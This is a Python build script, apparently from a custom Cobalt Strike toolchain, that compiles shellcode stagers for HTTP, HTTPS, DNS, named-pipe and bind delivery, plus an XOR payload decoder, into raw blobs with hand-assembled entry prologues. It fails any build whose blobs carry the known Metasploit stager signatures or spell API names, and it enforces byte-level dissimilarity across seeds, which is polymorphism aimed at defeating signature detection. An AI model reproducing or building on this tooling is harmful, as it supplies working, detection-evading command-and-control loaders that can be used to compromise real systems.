# -*- coding: utf-8 -*-
"""build.py - compile our stagers and take the code out of the objects.

For every protocol of the architecture and every seed: write hashes.h for
the seed (hashes.py), compile stagers/core.c to a plain COFF object, take
the code out exactly as the team server takes the loader out of its object
(coff.py = pe/OBJExecutableSimple), put the entry prologue in front, check
the result, and write <proto>.<arch>.s<seed>.bin plus a line in
manifest.txt.

And the decoder (xor.c, STANDALONE below) the same way on its own: the
decoder of &encode("xor"), one per architecture, its blob padded with zeros
to the byte its words begin at.

    x64:  58                 pop rax             the launcher's return address,
          48 83 E4 F0        and rsp, -16        the stack lined up for WinINet
          48 83 EC 30        sub rsp, 0x30       (the launcher's alignment is
          48 89 44 24 28     mov [rsp+28h],rax   not ours to choose), the
          48 8D 0D 0A 00 00 00  lea rcx,[rip+10]   address kept where the entry
          E8 xx xx xx xx     call stg_entry      may not write, rcx = where the
          48 83 C4 28        add rsp, 0x28       code begins (its argument)
          C3                 ret
    x86:  E8 00 00 00 00     call $+5
          58                 pop eax
          83 C0 10           add eax, 16         eax = where the code begins
          50                 push eax
          E8 xx xx xx xx     call stg_entry
          83 C4 04           add esp, 4          __cdecl: the caller cleans
          C2 04 00           ret 4               as a thread's __stdcall entry does

(prologue() below assembles both, and stager.h says why the entry gets an
argument instead of working out an address of its own.)

A build is red when
  - the object breaks a rule of the extraction (coff.py): a relocation that
    is not REL32 inside the code, a data section with bytes in it, ...
  - stg_entry is not in the code, or is reached by an absolute reference
  - the code is longer than --wall bytes
  - a blob starts like, or contains, the two Metasploit prologues the
    official stagers are known by, or spells an API or module name
  - two builds of one seed do not give the same bytes
  - two seeds of one stager are more alike than --max-sim (Dice over 4-byte
    shingles: 1.0 is the same bytes)

usage:
  build.py --arch x64|x86 --out DIR [--toolchain msvc|zig] [--seeds 0 1 ..]
           [--protos http https ..] [--wall 2304] [--max-sim 0.75] [--zig PATH]

--toolchain msvc is what CI runs (cl, /O1, the udrl job's flags). zig is for
a machine without MSVC: clang with MinGW headers, sizes to compare by and
blobs the self-test can run, but they are not what ships - the numbers
differ from MSVC's. exit 0 = every blob written and clean, 1 = not.
"""
import argparse
import hashlib
import re
import shutil
import struct
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import coff  # noqa: E402
import hashes  # noqa: E402

ZIG_DEFAULT = Path(r"C:\Users\Administrator\Desktop\cobaltstrike\_vendor\ziglang\ziglang\zig.exe")
TARGET = {"x64": "x86_64-windows-gnu", "x86": "x86-windows-gnu"}
# the define each protocol file is compiled with, and which architectures
# have it (dns and pipe are x86 only, as the official stagers were)
PROTOS = {"http": ("STG_PROTO_HTTP", "x64 x86"), "https": ("STG_PROTO_HTTPS", "x64 x86"),
          "dns": ("STG_PROTO_DNS", "x86"), "pipe": ("STG_PROTO_PIPE", "x86"),
          "bind": ("STG_PROTO_BIND", "x64 x86"), "xor": (None, "x64 x86")}
# the file core.c includes for each protocol (https is http.c once more)
SOURCE = {"http": "http.c", "https": "http.c", "dns": "dns.c", "pipe": "pipe.c", "bind": "bind.c"}
# the protocols that are no part of core.c, compiled on their own: xor.c is
# the decoder &encode("xor") puts in front of a payload (raw-first step 4c;
# ArtifactBridge used to take it out of resources/xor.bin and xor64.bin).
# Nothing to fetch and no API to find: the same prologue, the same rules, and
# the stagers' wire format at a fixed byte of the code (STG_X_WIRE - every
# decoder blob is padded with zeros to exactly that long). One seed: it has
# no shapes to vary, so two seeds would be the same bytes but for a constant.
STANDALONE = {"xor": "xor.c"}
ENTRY = {"x64": ["stg_entry"], "x86": ["_stg_entry", "stg_entry", "_stg_entry@4"]}
def prologue(arch, entry):
    """what stands in front of the code: a call to the entry at `entry`
    (REL32), with where the code begins as its one argument, and behind the
    call the way back to whoever started the thread - for the cases that end
    with a number instead of the stage. The constants in it are worked out
    from the lengths of its parts, never typed.

    x64 (31 bytes): pop rax / and rsp,-16 / sub rsp,0x30 / mov [rsp+0x28],rax
      / lea rcx,[rip+n] / call / add rsp,0x28 / ret.
      The thread starts with the one return address on the stack. At a
      function's first instruction rsp % 16 has to be 8 - the caller's rsp is
      16-aligned and the call pushed the address - so the call happens with
      rsp % 16 == 0. And the 32 bytes above the return address the call
      pushes are the callee's to write in (the Win64 shadow space: MSVC
      stores the register arguments there): the launcher's return address is
      kept above those, in the one slot more that the sub takes. A first
      version kept it as a second copy of itself one push lower and returned
      with ret 8 - and under MSVC every x64 stager died at once, because the
      entry's store of rcx went over that copy and the ret jumped to it
      (zig's clang does not store its arguments, so the self-test on the
      workstation never saw it). An earlier one still called with the wrong
      alignment: the entry ran with rsp % 16 == 0 and the first Win32 call
      that used an aligned SSE load of the stack (movaps in
      ntdll!RtlDosApplyFileIsolationRedirection_Ustr, inside LoadLibraryA)
      faulted with 0xc0000005.
    x86 (21 bytes): call $+5 / pop eax / add eax,n / push eax / call /
      add esp,4 / ret 4. The thread starts with [esp] = the launcher's return
      address and [esp+4] = its argument. The prologue pushes the argument of
      its own, stg_entry is __cdecl and leaves it, the add esp,4 takes it off
      again, and the ret 4 hands the launcher its stack the way a thread's
      __stdcall entry does (the launcher's argument goes with its return).
      There is no shadow space on x86: what a callee may write is its own
      arguments' slots, and the one it gets here is the prologue's."""
    if arch == "x64":
        post = b"\x48\x83\xC4\x28\xC3"                 # add rsp,0x28 ; ret
        head = b"\x58\x48\x83\xE4\xF0"                 # pop rax ; and rsp,-16
        head += b"\x48\x83\xEC\x30"                    # sub rsp,0x30: 0x28 + 8 keeps rsp % 16 where the call needs it
        head += b"\x48\x89\x44\x24\x28"                # mov [rsp+0x28],rax: above the 0x20 the callee may write
        total = len(head) + 7 + 5 + len(post)          # lea, call, post
        # lea rcx,[rip + disp]: rip is the instruction behind it (head + 7),
        # and the code begins at `total`
        pre = head + b"\x48\x8D\x0D" + struct.pack("<i", total - (len(head) + 7))
    else:
        post = b"\x83\xC4\x04\xC2\x04\x00"             # add esp,4 ; ret 4
        total = 5 + 1 + 3 + 1 + 5 + len(post)          # call $+5, pop, add, push, call, post
        # after call $+5 / pop eax, eax is 5: the code begins at `total`
        pre = b"\xE8\x00\x00\x00\x00\x58\x83\xC0" + bytes([total - 5]) + b"\x50"
    body = pre + b"\xE8" + struct.pack("<i", entry + len(post)) + post
    assert len(body) == total
    return body


def scan_limit():
    """STG_SCAN of stager.h: how far behind the code's first byte the entry
    looks for the configuration head"""
    m = re.search(r"^#define\s+STG_SCAN\s+(0x[0-9A-Fa-f]+|\d+)", (HERE / "stager.h").read_text(encoding="utf-8"), re.M)
    return int(m.group(1), 0) if m else None


def xor_wire():
    """STG_X_WIRE of xor.c: how many bytes behind the code's first byte the
    decoder's words begin - the prologue plus that is how long every decoder
    blob is made (zeros behind the code)"""
    m = re.search(r"^#define\s+STG_X_WIRE\s+(0x[0-9A-Fa-f]+|\d+)", (HERE / "xor.c").read_text(encoding="utf-8"), re.M)
    return int(m.group(1), 0) if m else None


# the wall: what a stager's file may be long. 2048 until 2026-12-08, when
# MSVC's bind.x64 came out at 2063-2131 bytes (run 47886179323; zig's clang
# makes 1827-1891 of the same code) and the build was red on it. It is 2304
# now; the entry's scan (stager.h, STG_SCAN, 2560) is still 256 bytes behind
# it, and the stagers that have a size that matters are where they were:
# http and https (1481-1545 and 1851-1915) for the PowerShell one-liners,
# dns (1857-1889) with a wall of its own in the question it asks.
WALL = 2304

# the Metasploit shellcode the official stagers are made of
MSF = [bytes.fromhex("fc e8 89 00 00 00 60 89 e5 31 d2 64"),
       bytes.fromhex("fc 48 83 e4 f0 e8 c8 00 00 00 41 51")]
# what must not be spelled anywhere in a blob
NAMES = [m.encode() for m in hashes.APIS] + [f.encode() for fs in hashes.APIS.values() for f in fs] + [b"kernel32", b"KERNEL32"]


def compile_one(toolchain, zig, arch, work, seed, define, source="core.c"):
    obj = work / "core.obj"
    work_h = str(work)
    defs = ["/DSTG_SEED=%d" % seed] + (["/D%s=1" % define] if define else [])
    if toolchain == "msvc":
        cmd = ["cl", "/nologo", "/W3", "/O1", "/GS-", "/Zl", "/Gy-", "/c"] + defs \
            + ["/I" + work_h, "/Fo" + str(obj), "/Fa" + str(work / "core.asm"), str(HERE / source)]
    else:
        cmd = [str(zig), "cc", "-target", TARGET[arch], "-c", "-Os", "-fno-stack-protector",
               "-fno-asynchronous-unwind-tables", "-fno-unwind-tables"] \
            + [d.replace("/D", "-D", 1) for d in defs] \
            + ["-I" + work_h, "-o", str(obj), str(HERE / source)]
    r = subprocess.run(cmd, cwd=str(HERE), capture_output=True, text=True, errors="replace")
    if r.returncode != 0 or not obj.exists():
        return None, "compile failed (%s):\n%s%s" % (toolchain, r.stdout[-3000:], r.stderr[-3000:])
    return obj.read_bytes(), None


def make_blob(obj, arch):
    """the code with its REL32 references fixed, behind the prologue"""
    r = coff.extract(obj, arch)
    problems = list(r["problems"])
    code = bytearray(r["code"])
    entry = None
    for name in ENTRY[arch]:
        if name in r["symbols"]:
            entry = r["symbols"][name]
            break
    if entry is None:
        problems.append("stg_entry is not in the code section")
        return None, problems, r, None
    # stg_entry must be reached by a REL32 reference from the prologue: its
    # own offset is enough for that, but it has to sit inside the code
    if entry >= len(code):
        problems.append("stg_entry is at %#x, past the end of the code" % entry)
    # A function in the section that nothing in the section refers to is
    # code every stager carries and no stager runs: an outlined copy of an
    # inline function that the compiler inlined everywhere and left in the
    # object anyway. MSVC /O1 did it for six of them - 347 bytes, a fifth of
    # the first x64 stager (run 47738532005's listing). An object whose
    # function symbols carry no size (zig's) cannot be asked: nothing is
    # said about it.
    dead, unknown = coff.unused_functions(obj, ENTRY[arch])
    if dead:
        problems.append("%d bytes in functions nothing calls (%s): outlined copies left in the object"
                        % (sum(size for _n, size in dead), ", ".join("%s %d" % x for x in dead)))
    # What stands behind stg_entry is its way back to whoever started the
    # thread, for the cases that end with a number instead of the stage (no
    # configuration, kernel32 not found): the launcher called the first byte
    # the way a thread is called, and this returns exactly as that call
    # expects (prologue() above has the two, instruction by instruction).
    # Behind the code, zeros to the first four-byte boundary counted from
    # the code's first byte: the configuration head goes there, and the
    # entry's scan (stg_config) starts at the code's first byte and steps
    # by four - so the team server only appends the block, and nothing has
    # to know here how long the prologue is.
    front = prologue(arch, entry)
    blob = front + bytes(code) + b"\0" * (-len(code) % 4)
    return blob, problems, r, entry


def shingles(b, n=4):
    return set(b[i:i + n] for i in range(len(b) - n + 1))


def dice(a, b):
    sa, sb = shingles(a), shingles(b)
    return 2.0 * len(sa & sb) / (len(sa) + len(sb)) if sa and sb else 0.0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--arch", required=True, choices=["x64", "x86"])
    ap.add_argument("--out", required=True)
    ap.add_argument("--toolchain", default="msvc", choices=["msvc", "zig"])
    ap.add_argument("--seeds", nargs="*", type=int, default=hashes.SEEDS)
    ap.add_argument("--protos", nargs="*")
    ap.add_argument("--wall", type=int, default=WALL)
    ap.add_argument("--max-sim", type=float, default=0.75)
    ap.add_argument("--zig", default=str(ZIG_DEFAULT))
    a = ap.parse_args()
    # absolute: the compiler runs with stagers/ as its working directory, and
    # its include and output paths are handed over as they are written here
    # (the first CI round gave cl a relative /I from the repository's root:
    # "Cannot open include file: 'hashes.h'")
    here = Path(a.out).resolve()
    work = here / "_work"
    work.mkdir(parents=True, exist_ok=True)
    protos = a.protos or [p for p, (_d, archs) in PROTOS.items()
                          if a.arch in archs and (HERE / SOURCE.get(p, STANDALONE.get(p, ""))).exists()]

    # the head follows the code, so the entry's scan (stager.h, STG_SCAN) has
    # to reach past the wall - and it must not reach past the blob's first
    # page either, or a blob without a head would read outside its allocation
    scan = scan_limit()
    front = len(prologue(a.arch, 0))
    if scan is None:
        print("stager.h does not define STG_SCAN")
        return 1
    if scan < a.wall + 4 or scan + front > 4096:
        print("stager.h's STG_SCAN (%#x) against the wall of %d: it has to be at least the wall + 4 and at most 4096 - %d (the prologue)"
              % (scan, a.wall, front))
        return 1
    if "xor" in protos:
        # the decoder's wall is the place its words begin (xor.c, STG_X_WIRE): the code has to
        # end in front of it, and a blob of exactly that many bytes that has nothing behind
        # it reads its eight bytes of head inside the blob's first page
        wire = xor_wire()
        if wire is None or wire % 4 or wire < 64 or 2 * wire + front > 4096:
            print("xor.c's STG_X_WIRE (%s): a multiple of 4, at least 64, and twice it plus the prologue (%d) at most 4096"
                  % ("none" if wire is None else "%#x" % wire, front))
            return 1

    blobs, bad, report = {}, 0, []
    for proto in protos:
        define, archs = PROTOS[proto]
        if a.arch not in archs:
            report.append("%s.%s: not an %s stager" % (proto, a.arch, a.arch))
            bad += 1
            continue
        made = {}
        for seed in ([0] if proto in STANDALONE else a.seeds):
            name = "%s.%s.s%d" % (proto, a.arch, seed)
            outs = []
            for attempt in (1, 2):
                w = work / (name if attempt == 1 else name + ".again")
                if w.exists():
                    shutil.rmtree(str(w))
                w.mkdir(parents=True)
                open(str(w / "hashes.h"), "w", newline="\n").write(hashes.header(hashes.params(seed)))
                obj, err = compile_one(a.toolchain, a.zig, a.arch, w, seed, define, STANDALONE.get(proto, "core.c"))
                if err:
                    report.append("%s: %s" % (name, err))
                    bad += 1
                    break
                blob, problems, info, entry = make_blob(obj, a.arch)
                if problems or blob is None:
                    report.append("%s: the code cannot be used:\n   %s" % (name, "\n   ".join(problems)))
                    bad += 1
                    break
                outs.append((blob, info, entry, w))
            if len(outs) != 2:
                continue
            blob, info, entry, w = outs[0]
            if outs[0][0] != outs[1][0]:
                report.append("%s: two builds differ (%d and %d bytes) - the build is not reproducible"
                              % (name, len(outs[0][0]), len(outs[1][0])))
                bad += 1
                continue
            shutil.rmtree(str(outs[1][3]))
            code = len(info["code"])
            notes = []
            if proto in STANDALONE:
                # every decoder blob is as long as the prologue plus the place its words begin
                # (xor.c counts from the code's first byte): zeros behind the code
                full = len(prologue(a.arch, 0)) + wire
                if len(blob) > full:
                    report.append("%s: %d bytes, past the byte %d of the code the words begin at" % (name, len(blob), wire))
                    bad += 1
                blob = blob + b"\0" * (full - len(blob))
            elif len(blob) > a.wall:
                report.append("%s: %d bytes, over the wall of %d" % (name, len(blob), a.wall))
                bad += 1
            for m in MSF:
                if blob.startswith(m) or m in blob:
                    report.append("%s: carries a Metasploit prologue (%s)" % (name, m.hex(" ")))
                    bad += 1
            for n in NAMES:
                if n in blob:
                    report.append("%s: spells %r" % (name, n.decode()))
                    bad += 1
            for n in info["notes"]:
                notes.append(n)
            made[seed] = blob
            blobs[name] = dict(blob=blob, proto=proto, seed=seed, code=code, entry=entry, sha=hashlib.sha256(blob).hexdigest())
            front = len(prologue(a.arch, 0))
            report.append("%-16s %4d bytes (code %d + prologue %d + zeros %d, entry at %d of the code; %d relocations)%s"
                          % (name, len(blob), code, front, len(blob) - code - front, entry, info["relocs"],
                             ("   note: " + "; ".join(notes)) if notes else ""))
        # how much two seeds of one stager have in common
        seeds = sorted(made)
        worst = 0.0
        for i, s1 in enumerate(seeds):
            for s2 in seeds[i + 1:]:
                d = dice(made[s1], made[s2])
                worst = max(worst, d)
                report.append("   %s: seed %d against seed %d alike %.2f" % (proto, s1, s2, d))
        if len(seeds) >= 2 and worst > a.max_sim:
            report.append("%s.%s: two seeds are alike %.2f, more than %.2f" % (proto, a.arch, worst, a.max_sim))
            bad += 1

    if bad:
        print("\n".join(report))
        print("\nFAIL - %d problem(s); nothing written to %s" % (bad, here))
        return 1
    # file, proto, arch, seed, the variant's two magics, the file's length, its sha256
    lines = ["# file\tproto\tarch\tseed\tmagic0\tmagic1\tblob\tsha256\t(stagers/build.py, %s)" % a.toolchain]
    for name in sorted(blobs):
        b = blobs[name]
        p = hashes.params(b["seed"])
        assert (len(b["blob"]) - len(prologue(a.arch, 0))) % 4 == 0, name
        (here / (name + ".bin")).write_bytes(b["blob"])
        lines.append("%s.bin\t%s\t%s\t%d\t%08x\t%08x\t%d\t%s"
                     % (name, b["proto"], a.arch, b["seed"], p.magic0, p.magic1, len(b["blob"]), b["sha"]))
    (here / "manifest.txt").write_text("\n".join(lines) + "\n", newline="\n", encoding="utf-8")
    print("\n".join(report))
    print("\nOK - %d stagers written to %s (%s):" % (len(blobs), here, a.toolchain))
    for name in sorted(blobs):
        print("   %-16s %5d bytes" % (name + ".bin", len(blobs[name]["blob"])))
    return 0


if __name__ == "__main__":
    sys.exit(main())
